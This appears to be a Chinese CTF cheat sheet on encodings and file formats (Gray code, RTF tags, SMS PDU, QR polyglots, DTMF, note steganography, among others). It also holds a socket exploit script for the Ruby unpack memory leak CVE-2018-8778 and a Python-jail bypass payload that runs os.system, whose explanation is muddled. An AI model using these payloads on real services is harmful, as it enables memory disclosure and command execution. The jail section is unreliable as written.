# CTF Misc - 高级编码与特殊格式

## 目录
- [Verilog/HDL](#veriloghdl)
- [格雷码循环编码（EHAX 2026）](#gray-code-cyclic-encoding-ehax-2026)
- [二叉树密钥编码](#binary-tree-key-encoding)
- [RTF 自定义标签数据提取（VolgaCTF 2013）](#rtf-custom-tag-data-extraction-volgactf-2013)
- [SMS PDU 解码与重组（RuCTF 2013）](#sms-pdu-decoding-and-reassembly-ructf-2013)
- [自动化多编码顺序求解器（HackIM 2016）](#automated-multi-encoding-sequential-solver-hackim-2016)
- [RFC 4042 UTF-9 解码（SECCON 2015）](#rfc-4042-utf-9-decoding-seccon-2015)
- [像素颜色二进制编码（Break In 2016）](#pixel-color-binary-encoding-break-in-2016)
- [十六进制数独 + 二维码拼装（BSidesSF 2026）](#hexadecimal-sudoku--qr-assembly-bsidessf-2026)
- [TOPKEK 二进制编码（Hack The Vote 2016）](#topkek-binary-encoding-hack-the-vote-2016)
- [MaxiCode 二维条码解码（CSAW CTF 2016）](#maxicode-2d-barcode-decoding-csaw-ctf-2016)
- [DTMF 音频配合多次按键手机键盘解码（h4ckc0n 2017）](#dtmf-audio-with-multi-tap-phone-keypad-decoding-h4ckc0n-2017)
- [音符音程隐写（DefCamp 2017）](#music-note-interval-steganography-defcamp-2017)
- [Ruby Array#unpack 缓冲区下越界读取 CVE-2018-8778（Codegate 2019）](#ruby-arrayunpack-buffer-under-read-cve-2018-8778-codegate-2019)
- [二进制网格文本转二维码图片 + XOR 密钥（Pragyan CTF 2019）](#binary-grid-text-to-qr-image--xor-key-pragyan-ctf-2019)

---

## Verilog/HDL

```python
# Translate Verilog logic to Python
def verilog_module(input_byte):
    wire_a = (input_byte >> 4) & 0xF
    wire_b = input_byte & 0xF
    return wire_a ^ wire_b
```

---

## 格雷码循环编码（EHAX 2026）

**模式（#808080）：** 带圆形轮盘的 Web 界面（5 个同心圆 = 5 位，32 个位置）。必须填入一个有效的格雷码序列，使相邻值恰好相差一位。

**格雷码性质：**
- N 位格雷码有 2^N 个唯一值
- 相邻值恰好相差 1 位（汉明距离 = 1）
- 该序列是**循环的**——旋转起始位置会产生另一个有效序列
- 标准转换：`gray = n ^ (n >> 1)`

```python
# Generate N-bit Gray code sequence
def gray_code(n_bits):
    return [i ^ (i >> 1) for i in range(1 << n_bits)]

# 5-bit Gray code: 32 values
seq = gray_code(5)
# [0, 1, 3, 2, 6, 7, 5, 4, 12, 13, 15, 14, 10, 11, 9, 8, ...]

# Rotate sequence by k positions (cyclic property)
def rotate(seq, k):
    return seq[k:] + seq[:k]

# If decoded output is ROT-N shifted, rotate the Gray code start by N positions
rotated = rotate(seq, 4)  # Shift start by 4
```

**关键洞察：** 如果解码输出看起来正确但有偏移（例如 ROT-4），那么格雷码的起始位置需要按相同偏移进行循环旋转。循环性保证所有旋转结果仍然是有效的格雷码。

**轮盘映射：** 每个同心圆 = 一个比特位。最内圈 = 第 0 位，最外圈 = 第 N-1 位。读取每个角度位置上的比特位，拼出 N 位值。

---

## 二叉树密钥编码

**编码：** `'0' → j = j*2 + 1`，`'1' → j = j*2 + 2`

**解码：**
```python
def decode_path(index):
    path = ""
    while index != 0:
        if index & 1:  # Odd = left ('0')
            path += "0"
            index = (index - 1) // 2
        else:          # Even = right ('1')
            path += "1"
            index = (index - 2) // 2
    return path[::-1]
```

---

## RTF 自定义标签数据提取（VolgaCTF 2013）

**模式：** 数据隐藏在自定义 RTF 控制序列中（例如 `{\*\volgactf412 [DATA]}`）。提取带编号的数据块，按索引排序，拼接后进行 base64 解码。

```python
import re, base64

rtf = open('document.rtf', 'r').read()
# Extract custom tags: {\*\volgactf<N> <DATA>}
blocks = re.findall(r'\{\\\*\\volgactf(\d+)\s+([^}]+)\}', rtf)
blocks.sort(key=lambda x: int(x[0]))  # Sort by numeric index
payload = ''.join(data for _, data in blocks)
flag = base64.b64decode(payload)
```

**关键洞察：** RTF 文件支持以 `\*` 为前缀的自定义控制序列（可忽略目标）。恶意数据或赛题数据隐藏在这些被忽略的字段中——标准 RTF 查看器会跳过它们。查找非标准的 `\*\` 标签，可用 `grep -oP '\\\\\\*\\\\[a-z]+\d*' document.rtf`。

---

## SMS PDU 解码与重组（RuCTF 2013）

**模式：** 截获的十六进制字符串是 GSM SMS-SUBMIT PDU（协议数据单元）帧。拼接式 SMS 消息需要按序号通过 UDH（用户数据头）进行重组。

```python
from smspdu import SMS_SUBMIT

# Read PDU hex strings (one per line)
pdus = [line.strip() for line in open('sms_intercept.txt')]

# Sort by concatenation sequence number (bytes 38-40 in hex)
pdus.sort(key=lambda pdu: int(pdu[38:40], 16))

# Extract and concatenate user data
payload = b''
for pdu in pdus:
    sms = SMS_SUBMIT.fromPDU(pdu[2:], '')  # Skip first byte (SMSC length)
    payload += sms.user_data.encode() if isinstance(sms.user_data, str) else sms.user_data

# Payload is often base64 — decode to get embedded file
import base64
with open('output.png', 'wb') as f:
    f.write(base64.b64decode(payload))
```

**关键洞察：** SMS PDU 格式：`0041000B91` 前缀标识 SMS-SUBMIT。第 29-40 字节处的 UDH 字段包含 `05000301XXYY`，其中 XX=总分段数，YY=序号。安装 `smspdu` 库（`pip install smspdu`）可实现自动解析。输出通常是 base64 编码的图片——用反向图片搜索识别其主题。

---

## 自动化多编码顺序求解器（HackIM 2016）

有些赛题需要连续解码 25 层以上不同编码。编写一个自动化解码器：

```python
import base64, zlib, gzip, bz2, lzma, codecs

def auto_decode(data):
    """Try each encoding and return first successful decode"""
    decoders = [
        ('base64', lambda d: base64.b64decode(d)),
        ('base32', lambda d: base64.b32decode(d)),
        ('base16', lambda d: base64.b16decode(d.upper())),
        ('zlib',   lambda d: zlib.decompress(d if isinstance(d, bytes) else d.encode())),  # 78 01 / 78 9c
        ('gzip',   lambda d: gzip.decompress(d if isinstance(d, bytes) else d.encode())),  # 1f 8b
        ('bz2',    lambda d: bz2.decompress(d if isinstance(d, bytes) else d.encode())),   # BZh
        ('lzma',   lambda d: lzma.decompress(d if isinstance(d, bytes) else d.encode())),  # fd 37 7a 58 5a 00
        ('rot13',  lambda d: codecs.decode(d, 'rot_13')),
        ('hex',    lambda d: bytes.fromhex(d if isinstance(d, str) else d.decode())),
        ('binary', lambda d: bytes(int(d[i:i+8], 2) for i in range(0, len(d.strip()), 8))),
        ('ebcdic', lambda d: d.decode('cp500') if isinstance(d, bytes) else d.encode().decode('cp500')),
    ]

    for name, decoder in decoders:
        try:
            result = decoder(data)
            if result and len(result) > 0:
                return name, result
        except:
            continue
    return None, data

# Chain decoder
data = initial_input
for i in range(50):  # Max layers
    name, data = auto_decode(data)
    if name is None:
        break
    print(f"Layer {i}: {name}")
```

根据需要加入 Brainfuck 检测（仅包含 `+-<>[].,` 字符）以及其他深奥语言。

### 二维码多态文件工作流——PNG/JAR/ZIP 重叠

**模式：** 一个同时也是有效 ZIP/JAR 的 `.png` 文件（多态文件/polyglot）。`file` 会报告多种类型，二维码仍可解码，但在 `IEND` 之后隐藏了附加的归档数据。

**工作流：**
```bash
file polyglot.png              # e.g. "PNG image data, Zip archive data"
binwalk polyglot.png           # list embedded files/offsets
pngcheck -v polyglot.png       # verify chunks, show trailing bytes after IEND
7z l polyglot.png              # list archive contents even with PNG header
# extract appended ZIP/JAR — prefer archive-aware extraction:
binwalk -e polyglot.png        # carve by signature (robust)
7z x polyglot.png -oout/       # 7z scans for central directory (robust)
# NOTE: `tail -c` after IEND is fragile — it assumes the payload starts at a
# fixed offset past the IEND marker and breaks on stray chunks, ancillary data,
# or non-appended (interleaved) polyglots. Prefer `binwalk -e` / `7z x` above.
# Last-resort manual carve only:
# tail -c +$(($(grep -aob IEND polyglot.png | tail -1 | cut -d: -f1)+8)) polyglot.png > hidden.zip

# LSB / bit-plane stego inside QR PNG
zsteg -a polyglot.png          # check all bit planes
zsteg --all polyglot.png
zsteg -E b1,r,msb,xy polyglot.png  # brute bit planes
```

**关键洞察：** 有效的二维码多态文件滥用 PNG 的 `IEND` 作为逻辑 EOF——解码器在 `IEND` 处停止，而 ZIP 读取器会在文件任意位置扫描 `PK` 中央目录结束记录。务必运行 `pngcheck` + `7z l` + `tail after IEND` + `zsteg bit planes`（针对被 `file`/`binwalk` 标记为多格式的二维码图片）。

**参考：**
- MDPI Applied Sciences——QR 次优 / 纠错容量分析，表明 QR 掩码可隐藏多态 payload（`MDPI` QR suboptimal）
- arXiv——多态文件 / 图像隐写综述及 PNG 块滥用（`arxiv polyglot`）

---

### Brainfuck 双解释器——通过省略号构造 bf_eval==eval 相等

**模式：** 受限 Python 环境中 `eval` 被过滤，但暴露了 `bf_eval`（或类似的 Brainfuck 解释器）；`bf_eval` 在 Brainfuck 执行完成后会在内部调用 `eval`。构造 payload 使 `bf_eval(code) == eval(code)`，从而通过 Brainfuck 路径夹带 Python。

**技术：** 使用 `...`（`Ellipsis`）对象——`...` 是一个单例，求值为真，且在两个解释器中语法都有效。用 `...` 填充 Brainfuck 代码，使两个解释器返回相同的值：

```python
# Ellipsis craft — bf_eval==eval equality
# In Python: ... == Ellipsis, and ... is truthy / ignored in some contexts
# In BF: `...` are treated as no-ops/comments (non-BF chars ignored)

payload = "..." + bf_code + "..."  # bf_eval ignores ... ; eval sees Ellipsis tuple padding
assert bf_eval(payload) == eval(payload)  # equality gate bypass

# Example: execute os.system via bf_eval which wraps eval
bf_payload = "..." + ",[.,]" + "..."  # BF no-op padding via Ellipsis
# If bf_eval does: return eval(bf_interpret(code))
# then bf_interpret("...") == "" -> eval("") fallback, but "..." as Python is Ellipsis
# Use: bf_eval("...;__import__('os').system('id')") == eval("...;__import__('os').system('id')")
```

**关键洞察：** 双解释器 jail 通过比较 `bf_eval(x) == eval(x)` 来只允许"纯 Brainfuck"输入。`...`（`Ellipsis`）起到了桥梁作用，因为 Brainfuck 会忽略非 `+-<>[].,` 字符，而 Python 会把 `...` 求值为合法常量——用 `...` 作为前缀/后缀构造输入，使双方产生完全相同的输出，从而绕过相等性检查。

---

## RFC 4042 UTF-9 解码（SECCON 2015）

RFC 4042（愚人节 RFC）定义了 UTF-9，这是一种在 9 位字节系统上表示 Unicode 的 9 位编码：

- 每个 9 位"字节"有一个延续位（MSB）：1 = 后续还有字节，0 = 最后一个字节
- 低 8 位包含字符数据
- 多字节序列将这些 8 位部分拼接起来

```python
def decode_utf9(data_bits):
    """Decode UTF-9 from a bitstring"""
    chars = []
    i = 0
    while i < len(data_bits):
        # Read 9-bit units until continuation bit is 0
        codepoint_bits = ''
        while i + 9 <= len(data_bits):
            continuation = int(data_bits[i])
            codepoint_bits += data_bits[i+1:i+9]
            i += 9
            if continuation == 0:
                break
        if codepoint_bits:
            chars.append(chr(int(codepoint_bits, 2)))
    return ''.join(chars)

# Convert octal/hex input to binary first
binary_string = bin(int(octal_data, 8))[2:]
result = decode_utf9(binary_string)
```

**关键洞察：** 在题目描述中寻找 "4042" 或 "UTF-9"。愚人节 RFC 系列（RFC 1149、2549、4042）偶尔会出现在 CTF 中。

---

## 像素颜色二进制编码（Break In 2016）

窄图像（7-8 像素宽）可能把 ASCII 字符编码为二进制像素行：

```python
from PIL import Image

img = Image.open('challenge.png')
pixels = img.load()
width, height = img.size

text = ''
for y in range(height):
    bits = ''
    for x in range(width):
        r, g, b = pixels[x, y][:3]
        # Red pixel = 1, Black pixel = 0 (or white=1, black=0)
        bits += '1' if r > 128 else '0'

    # Pad to 8 bits if needed (7-pixel-wide images)
    if len(bits) == 7:
        bits = '0' + bits  # Prepend leading zero

    text += chr(int(bits, 2))

print(text)
```

**关键洞察：** 图像宽度为 7 或 8 像素强烈暗示二进制字符编码（7 位 ASCII 或 8 位）。检查各颜色通道和亮度阈值。

---

### 十六进制数独 + 二维码拼装（BSidesSF 2026）

**模式（hexhaustion）：** Flag 编码在 4 个二维码中，每个二维码包含一个 16x16 十六进制数独网格的一个象限。求解数独，把主对角线上的值作为十六进制字节对读取，转换为 ASCII 即得 flag。

**求解步骤：**

1. **扫描二维码：** 使用 `zbarimg` 或 `pyzbar` 解码全部 4 个二维码
2. **拼装网格：** 每个二维码包含一个象限（8x8），其中有十六进制值（0-F）和空格
3. **求解 16x16 数独：** 按标准数独规则使用十六进制数字（0-F）——每行、每列和每个 4x4 宫格中每个数字恰好出现一次
4. **提取 flag：** 读取 i=0..15 的对角线值 `grid[i][i]`，两两组合为字节，按 ASCII 解码

```python
from itertools import product

def solve_hex_sudoku(grid):
    """Solve 16x16 Sudoku with hex digits 0-F using backtracking."""
    digits = set(range(16))

    def possible(r, c):
        used = set()
        used.update(grid[r])              # Row
        used.update(grid[i][c] for i in range(16))  # Column
        br, bc = (r // 4) * 4, (c // 4) * 4  # 4x4 box
        for i, j in product(range(br, br+4), range(bc, bc+4)):
            used.update({grid[i][j]})
        used.discard(-1)  # -1 = blank
        return digits - used

    def solve():
        for r, c in product(range(16), range(16)):
            if grid[r][c] == -1:
                for d in possible(r, c):
                    grid[r][c] = d
                    if solve():
                        return True
                    grid[r][c] = -1
                return False
        return True

    solve()
    return grid

# Read diagonal and convert to ASCII
solved = solve_hex_sudoku(grid)
diag_hex = ''.join(format(solved[i][i], 'X') for i in range(16))
flag = bytes.fromhex(diag_hex).decode('ascii')
print(flag)  # e.g., "HYPOAXIS"
```

**关键洞察：** 二维码既是分发机制（把谜题拆成 4 块），也是数据编码层。真正的 flag 编码藏在数独解的对角线值中，将其解释为十六进制字节即可。

**识别时机：** 赛题分发了多个二维码，提到 "hex"、"nibbles" 或 "16x16 grid"。二维码内容包含带空格/下划线的十六进制字符。

**参考：** BSidesSF 2026 "hexhaustion"

---

### TOPKEK 二进制编码（Hack The Vote 2016）

自定义二进制编码，其中 `KEK` 表示第 0 位，`TOP` 表示第 1 位。感叹号表示比特重复次数。

```python
def decode_topkek(encoded):
    """Decode TOPKEK encoding: KEK=0, TOP=1, !=repeat count"""
    tokens = encoded.split()
    bits = ""

    for token in tokens:
        # Count exclamation marks: repeats = number of '!' (bare word = 1 copy)
        base = token.replace('!', '')
        repeats = len(token) - len(base)
        if repeats == 0:
            repeats = 1

        if base == "KEK":
            bits += "0" * repeats
        elif base == "TOP":
            bits += "1" * repeats

    # Convert bit string to ASCII
    message = ""
    for i in range(0, len(bits), 8):
        byte = bits[i:i+8]
        if len(byte) == 8:
            message += chr(int(byte, 2))

    return message

# Example: "KEK! TOP!! KEK TOP!"
# = "0" + "11" + "0" + "1" = "0110 1..."
```

**关键洞察：** TOPKEK 是 CTF 特有的编码。通过`TOP`/`KEK` 单词及不同数量的 `!` 后缀模式来识别。`!` 的数量就是重复次数（没有 `!` 的裸词表示一份）；例如 `TOP!!` 解码为 `11`。解码为二进制，然后按 8 位字节分组转为 ASCII。

---

### MaxiCode 二维条码解码（CSAW CTF 2016）

MaxiCode 是一种由 UPS 使用的六边形二维条码，偶尔出现在 CTF 取证题中。

```bash
# Identify MaxiCode: distinctive bullseye center pattern
# with hexagonal dot matrix (unlike QR's square modules)

# Decode using zxing library:
# Online: https://zxing.org/w/decode.jspx (upload image)

# Python — prefer zxing-cpp (pyzbar/ZBar does not support MaxiCode):
# pip install zxing-cpp Pillow
python3 -c "
import zxingcpp
from PIL import Image
results = zxingcpp.read_barcodes(Image.open('maxicode.gif'))
for r in results: print(r.format, r.text)
"

# Java zxing command-line:
java -cp javase.jar:core.jar com.google.zxing.client.j2se.CommandLineRunner maxicode.gif

# Alternative: use online decoders
# - https://products.aspose.app/barcode/recognize
# - https://www.onlinebarcodereader.com/
```

**关键洞察：** MaxiCode 具有独特的靶心中心（3 个同心圆），外围是六边形网格。标准二维码解码器无法读取它。使用原生支持 MaxiCode 的 zxing（Java），或者使用在线条码解码器。MaxiCode 常见于运输标签、CTF 取证磁盘镜像以及嵌入在其他文件中的场景。

---

### DTMF 音频与多次按键手机键盘解码（h4ckc0n 2017）

**模式：** 音频文件中包含 DTMF 电话键盘音。这是两层编码：首先把音调解码为数字序列，然后把分组后的数字按多次按键手机键盘输入解码（重复按键选择字母）。

**第 1 步——将 DTMF 音调解码为数字：** 使用 Audacity 的频谱图视图或在线 DTMF 解码器识别音调对。停顿/间隔表示单词或分组边界。

**第 2 步——解码多次按键键盘：** 按按键序列对数字分组，然后映射为字母：

```python
# Multi-tap decode mapping
T9 = {
    '2':'a',  '22':'b',  '222':'c',
    '3':'d',  '33':'e',  '333':'f',
    '4':'g',  '44':'h',  '444':'i',
    '5':'j',  '55':'k',  '555':'l',
    '6':'m',  '66':'n',  '666':'o',
    '7':'p',  '77':'q',  '777':'r', '7777':'s',
    '8':'t',  '88':'u',  '888':'v',
    '9':'w',  '99':'x',  '999':'y', '9999':'z',
}

def decode_multitap(groups):
    """groups: list of strings like ['444', '88', '2', ...]"""
    return ''.join(T9.get(g, '?') for g in groups)
```

**关键洞察：** 两层编码——DTMF 音调编码数字，然后数字序列使用多次按键手机键盘映射。用 Audacity 的频谱图识别停顿位置作为分组边界。每一段相同的连续数字映射为一个字母；停顿用于分隔同一个数字键上的不同按键。

---

### 音符音程隐写（DefCamp 2017）

**模式：** 将 MP3 记谱为音符。flag 编码为成对的音符，其中每个音符根据其在 D 大调音阶中的位置（音级）映射为一个半字节（4 位）。两个半字节组合成一个字节/字符。

**编码方案：**
- D 大调音级 0–7 映射为半字节值 0–7（3 位半字节）或 0–15（4 位半字节），取决于变体
- 每对连续音符编码一个字符：`(note1 << 4) | note2`
- 开头/结尾已知的 flag 前缀/后缀（例如 `CTF{...}`）可揭示字母表映射

**恢复方法：**

```python
# Example: D major scale degree → nibble value
# D=0, E=1, F#=2, G=3, A=4, B=5, C#=6, D(octave)=7
scale = {'D': 0, 'E': 1, 'F#': 2, 'G': 3, 'A': 4, 'B': 5, 'C#': 6}

notes = ['A', 'D', 'G', 'E', ...]  # transcribed from audio

chars = []
for i in range(0, len(notes) - 1, 2):
    hi = scale[notes[i]]
    lo = scale[notes[i+1]]
    chars.append(chr((hi << 4) | lo))

print(''.join(chars))
```

**关键洞察：** 开头和结尾的已知明文（如 `CTF{` 和 `}` 的 flag 格式）可揭示编码字母表——把已知字符反向映射回它们的音符对，以确认音级分配。音阶音级 = 半字节值；成对音符 = 一个字节。

---

## Ruby Array#unpack 缓冲区下越界读取 CVE-2018-8778（Codegate 2019）

**模式：** Ruby 服务使用攻击者可控的格式字符串调用 `String#unpack`（或 `Array#pack`）。在 2.5.1 之前的 Ruby 中，过大的 `@N` 偏移会与有符号整数比较，因此巨大的 N 会回绕成负指针偏移——`unpack` 随后从字符串缓冲区*之前*的内存读取字节并作为整数输出。再结合把用户输入放进格式字符串的常见 bug（例如 `input.unpack("C*#{input}.length")`），就能得到任意内存转储原语。

```python
# Remote Ruby server evaluates: input.unpack("C*#{input}.length")
# Supplying "@HUGECHUNK1200000" as input builds format "C*@HUGECHUNK1200000.length"
# which unpack parses as: @<offset> C<count> -> read <count> bytes from far offset.
import socket
payload = b'@18446744073708351616C1200000\n1\n'   # 2**64 - 0x1C0000
s = socket.create_connection(('target', 12137))
s.sendall(payload)
data = b''
while True:
    chunk = s.recv(4096)
    if not chunk:
        break
    data += chunk

# Each emitted line is one int (byte value from leaked memory)
import string
out = ''.join(
    chr(int(line)) for line in data.decode(errors='ignore').splitlines()
    if line.strip().isdigit() and chr(int(line)) in string.printable
)
import re
print(re.findall(r'FLAG\{[^}]*\}', out))
```

**关键洞察：** `String#unpack` 本身并不危险——当 (a) 格式字符串由攻击者控制（格式注入模式，等价于 `printf` 类 bug），且 (b) Ruby 运行时版本低于 2.5.1（CVE-2018-8778）时，它就会变得极其危险。巨大的 `@N` 偏移可泄露任意内存。务必审计将用户输入插值到 `pack`/`unpack`/`sprintf` 模板中的 Ruby 服务。

**参考：** Codegate CTF 2019 预赛——mini converter，writeup 13209

---

## 二进制网格文本转二维码图片 + XOR 密钥（Pragyan CTF 2019）

**模式：** 文本文件只包含 `0` 和 `1` 字符（通常每行一个，或带有随机换行）。去除空白，验证长度是完全平方数（或已知的 W*H），渲染为像素网格，然后用 `pyzbar` 解码。二维码 payload 是十六进制编码的，必须用重复密钥（通常是 `flag` 或题目名称）进行 XOR，才能得到 flag。

```python
from PIL import Image, ImageDraw
from pyzbar.pyzbar import decode

raw = open('01qr').read()
bits = ''.join(c for c in raw if c in '01')
# Guess dimensions
import math
n = int(math.isqrt(len(bits)))
assert n * n == len(bits), f'not square: {len(bits)}'

scale = 5
img = Image.new('RGB', (n * scale, n * scale), (255, 255, 255))
d = ImageDraw.Draw(img)
for i in range(n):
    for j in range(n):
        if bits[i * n + j] == '0':           # 0 == black in this challenge
            d.rectangle((j*scale, i*scale,
                         j*scale + scale, i*scale + scale), fill=(0, 0, 0))
img.save('qr.png')

hexstr = decode(img)[0].data.decode()
ct = bytes.fromhex(hexstr)
key = b'flag'
pt = bytes(b ^ key[i % len(key)] for i, b in enumerate(ct))
print(pt)
```

**关键洞察：** 二进制网格文本文件通常是"请渲染我"型谜题——每一位一个像素，放大 4-8 倍，以便 `zbarimg`/`pyzbar` 能定位定位图案。如果解码出的字节看起来可打印但毫无意义（例如 `9YQ8S_VY^`），尝试用单词 `flag`、CTF 名称或 `ctf{` 进行短重复密钥 XOR——将密文前 5 个字节与 `pctf{` 做 XOR 即可立刻恢复密钥。

**参考：** Pragyan CTF 2019——EXORcism，writeup 13835
